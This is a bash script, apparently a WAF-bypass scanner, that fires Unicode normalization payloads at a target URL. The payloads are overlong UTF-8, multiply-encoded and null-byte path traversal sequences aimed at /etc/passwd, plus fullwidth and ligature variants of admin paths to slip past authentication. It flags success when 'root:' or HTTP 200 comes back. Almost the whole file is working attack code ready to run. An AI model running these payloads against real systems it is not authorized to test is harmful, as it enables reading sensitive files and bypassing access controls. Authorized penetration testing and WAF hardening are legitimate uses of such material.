#!/usr/bin/env bash
set -euo pipefail

usage() {
    cat <<EOF
Usage: $(basename "$0") [OPTIONS] <target> <output_dir>

Test WAF bypass techniques using Unicode normalization payloads.

Arguments:
  target       Target URL
  output_dir   Directory to store results

Options:
  -p <path>    Path to test (relative, e.g., /admin) [default: /]
  -H <header>  Extra header (can be specified multiple times)
  -A <token>   Auth token (Bearer)
  -C <cookie>  Cookie string
  -h           Show this help message

Exit codes:
  0  Success
  1  General error
  3  Rate limit detected
  4  Tool crash
  5  Fatal error
EOF
    exit 1
}

TEST_PATH="/"
EXTRA_HEADERS=()
AUTH_TOKEN=""
COOKIE=""
TARGET=""
OUTPUT_DIR=""

while getopts ":p:H:A:C:h" opt; do
    case $opt in
        p) TEST_PATH="$OPTARG" ;;
        H) EXTRA_HEADERS+=("-H" "$OPTARG") ;;
        A) AUTH_TOKEN="$OPTARG" ;;
        C) COOKIE="$OPTARG" ;;
        h) usage ;;
        :) echo "[ERROR] Option -$OPTARG requires an argument." >&2; exit 1 ;;
        \?) echo "[ERROR] Unknown option: -$OPTARG" >&2; exit 1 ;;
    esac
done
shift $((OPTIND - 1))

TARGET="${1:-}"
OUTPUT_DIR="${2:-}"

if [[ -z "$TARGET" || -z "$OUTPUT_DIR" ]]; then
    echo "[ERROR] target and output_dir are required." >&2
    usage
fi

# --- Tool check ---
if ! command -v curl &>/dev/null; then
    echo "[ERROR] curl is not installed or not in PATH." >&2
    exit 5
fi

if ! command -v python3 &>/dev/null; then
    echo "[ERROR] python3 is not installed or not in PATH." >&2
    exit 5
fi

mkdir -p "$OUTPUT_DIR"
RESULT_FILE="$OUTPUT_DIR/unicode_results.json"
RESPONSES_DIR="$OUTPUT_DIR/unicode_responses"
mkdir -p "$RESPONSES_DIR"

# Build common curl args
CURL_ARGS=(-s -m 30)
[[ -n "$AUTH_TOKEN" ]] && CURL_ARGS+=(-H "Authorization: Bearer $AUTH_TOKEN")
[[ -n "$COOKIE" ]] && CURL_ARGS+=(-b "$COOKIE")
CURL_ARGS+=("${EXTRA_HEADERS[@]}")

# Strip trailing slash from target
TARGET_BASE="${TARGET%/}"

# --- Baseline ---
BASELINE_FILE="$RESPONSES_DIR/baseline.txt"
BASELINE_CODE=$(curl "${CURL_ARGS[@]}" -o "$BASELINE_FILE" -w "%{http_code}" \
    "${TARGET_BASE}${TEST_PATH}" 2>/dev/null || echo "000")
echo "[INFO] Baseline: HTTP $BASELINE_CODE for ${TARGET_BASE}${TEST_PATH}" >&2

FINDINGS=()

# --- Test Category 1: Path Traversal via Overlong UTF-8 ---
echo "[INFO] Testing overlong UTF-8 path traversal..." >&2

declare -A TRAVERSAL_PAYLOADS=(
    ["%C0%AE%C0%AE/"]="Overlong UTF-8 .. (CVE-2007-0450 style)"
    ["%C0%AF"]="Overlong UTF-8 / (forward slash)"
    ["%C1%9C"]="Overlong UTF-8 backslash"
    ["..%C0%AF"]="Mixed: .. + overlong /"
    ["%C0%AE%C0%AE%C0%AF"]="Full overlong ../..  "
    ["%2e%2e%2f"]="Double-encoded ../"
    ["%2e%2e%c0%af"]="Mixed encoding ../"
    ["..%255c"]="Double-encoded backslash"
    ["%252e%252e%252f"]="Triple-encoded ../"
    ["....//"]="4-dot bypass"
    ["..%00/"]="Null byte in traversal"
)

for PAYLOAD in "${!TRAVERSAL_PAYLOADS[@]}"; do
    DESC="${TRAVERSAL_PAYLOADS[$PAYLOAD]}"
    RESP_FILE="$RESPONSES_DIR/traversal_$(echo "$PAYLOAD" | tr -dc 'a-zA-Z0-9_' | head -c 20).txt"

    TEST_URL="${TARGET_BASE}/${PAYLOAD}etc/passwd"
    HTTP_CODE=$(curl "${CURL_ARGS[@]}" -o "$RESP_FILE" -w "%{http_code}" \
        --path-as-is "$TEST_URL" 2>/dev/null || echo "000")

    RESP_CONTENT=$(cat "$RESP_FILE" 2>/dev/null || true)
    TRAVERSAL_SUCCESS=false

    if echo "$RESP_CONTENT" | grep -q "root:" 2>/dev/null; then
        TRAVERSAL_SUCCESS=true
        echo "[CRITICAL] Path traversal success with: $PAYLOAD" >&2
    fi

    FINDING="{\"category\": \"path_traversal\", \"payload\": $(python3 -c "import json; print(json.dumps('$PAYLOAD'))"), \"description\": $(python3 -c "import json; print(json.dumps('$DESC'))"), \"test_url\": $(python3 -c "import json; print(json.dumps('$TEST_URL'))"), \"http_code\": \"$HTTP_CODE\", \"success\": $TRAVERSAL_SUCCESS}"
    FINDINGS+=("$FINDING")
done

# --- Test Category 2: Authentication bypass via fullwidth/unicode chars ---
echo "[INFO] Testing fullwidth Unicode authentication bypass..." >&2

python3 - <<'PYEOF' > "$OUTPUT_DIR/unicode_payloads.txt"
# Generate Unicode bypass payloads for common admin paths
import unicodedata

# Fullwidth equivalents (FF01-FF5E range)
def to_fullwidth(s):
    result = []
    for c in s:
        if 'a' <= c <= 'z' or 'A' <= c <= 'Z' or '0' <= c <= '9':
            result.append(chr(ord(c) - 0x20 + 0xFF00))
        else:
            result.append(c)
    return ''.join(result)

test_words = ['admin', 'administrator', 'login', 'dashboard', 'config', 'setup', 'api']

for word in test_words:
    fw = to_fullwidth(word)
    print(f"{word}|{fw}|fullwidth")

# Unicode case folding examples
case_fold = [
    ('ß', 'ss', 'German_sharp_s'),
    ('ﬁ', 'fi', 'fi_ligature'),
    ('ﬀ', 'ff', 'ff_ligature'),
    ('Ⅰ', 'I', 'Roman_numeral'),
    ('℃', 'C', 'degree_celsius'),
    ('①', '1', 'circled_digit'),
]
for uni, ascii_eq, name in case_fold:
    print(f"{ascii_eq}|{uni}|{name}")
PYEOF

while IFS='|' read -r ORIGINAL UNICODE_VER CATEGORY; do
    [[ -z "$ORIGINAL" || "$ORIGINAL" == \#* ]] && continue

    RESP_FILE="$RESPONSES_DIR/unicode_auth_${CATEGORY}.txt"
    TEST_URL="${TARGET_BASE}/${UNICODE_VER}/"

    HTTP_CODE=$(curl "${CURL_ARGS[@]}" -o "$RESP_FILE" -w "%{http_code}" \
        "$TEST_URL" 2>/dev/null || echo "000")

    BYPASS_DETECTED=false
    # If we get 200 but baseline for /admin would be 403/401
    if [[ "$HTTP_CODE" == "200" ]]; then
        BYPASS_DETECTED=true
        echo "[FOUND] Unicode auth bypass: $UNICODE_VER -> HTTP $HTTP_CODE" >&2
    fi

    FINDING="{\"category\": \"unicode_auth_bypass\", \"original\": $(python3 -c "import json; print(json.dumps('$ORIGINAL'))"), \"unicode_variant\": $(python3 -c "import json; print(json.dumps('$UNICODE_VER'))"), \"normalization_type\": \"$CATEGORY\", \"test_url\": $(python3 -c "import json; print(json.dumps('$TEST_URL'))"), \"http_code\": \"$HTTP_CODE\", \"bypass_detected\": $BYPASS_DETECTED}"
    FINDINGS+=("$FINDING")
done < "$OUTPUT_DIR/unicode_payloads.txt"

# --- Test Category 3: NFKC/NFKD normalization difference ---
echo "[INFO] Testing NFKC/NFKD normalization bypass..." >&2

python3 - <<'PYEOF' > "$OUTPUT_DIR/nfkc_payloads.txt"
import unicodedata

# Characters that normalize differently under NFKC vs original
test_cases = [
    ('\uff0e\uff0e\uff0f', '../', 'fullwidth_dotdot_slash'),
    ('\u2024\u2024\u2215', '../', 'one_dot_leader_slash'),
    ('\u2025', '..', 'two_dot_leader'),
    ('\u2026', '...', 'horizontal_ellipsis'),
    ('\u00a0', ' ', 'non_breaking_space'),
    ('\u200b', '', 'zero_width_space'),
    ('\ufeff', '', 'BOM'),
    ('\u202e', '', 'right_to_left_override'),
    ('\u0660', '0', 'arabic_zero'),
    ('\u0661', '1', 'arabic_one'),
]

for original, normalized, name in test_cases:
    encoded = ''.join(f'%{b:02X}' for b in original.encode('utf-8'))
    print(f"{encoded}|{normalized}|{name}")
PYEOF

while IFS='|' read -r ENCODED NORMALIZED NAME; do
    [[ -z "$ENCODED" ]] && continue
    RESP_FILE="$RESPONSES_DIR/nfkc_${NAME}.txt"
    TEST_URL="${TARGET_BASE}/..${ENCODED}etc/passwd"

    HTTP_CODE=$(curl "${CURL_ARGS[@]}" -o "$RESP_FILE" -w "%{http_code}" \
        --path-as-is "$TEST_URL" 2>/dev/null || echo "000")

    RESP_CONTENT=$(cat "$RESP_FILE" 2>/dev/null || true)
    SUCCESS=false
    [[ "$RESP_CONTENT" == *"root:"* ]] && SUCCESS=true

    FINDING="{\"category\": \"nfkc_normalization\", \"encoded\": $(python3 -c "import json; print(json.dumps('$ENCODED'))"), \"normalized\": $(python3 -c "import json; print(json.dumps('$NORMALIZED'))"), \"name\": \"$NAME\", \"http_code\": \"$HTTP_CODE\", \"success\": $SUCCESS}"
    FINDINGS+=("$FINDING")
done < "$OUTPUT_DIR/nfkc_payloads.txt"

# --- Build final JSON ---
python3 - <<PYEOF > "$RESULT_FILE"
import json
import os

findings_raw = r"""$(printf '%s\n' "${FINDINGS[@]:-}")"""
findings = []

for line in findings_raw.splitlines():
    line = line.strip()
    if line.startswith("{"):
        try:
            findings.append(json.loads(line))
        except json.JSONDecodeError:
            pass

successful = [f for f in findings if f.get("success") or f.get("bypass_detected") or f.get("traversal_success")]

output = {
    "scan_type": "unicode_bypass",
    "target": "$TARGET",
    "test_path": "$TEST_PATH",
    "baseline_http_code": "$BASELINE_CODE",
    "total_tests": len(findings),
    "successful_bypasses": len(successful),
    "successful_findings": successful,
    "all_findings": findings,
    "meta": {
        "categories_tested": ["path_traversal_overlong_utf8", "fullwidth_auth_bypass", "nfkc_normalization"],
        "responses_dir": "$RESPONSES_DIR"
    }
}
print(json.dumps(output, indent=2, ensure_ascii=False))
PYEOF

echo "[INFO] Results written to $RESULT_FILE" >&2
exit 0
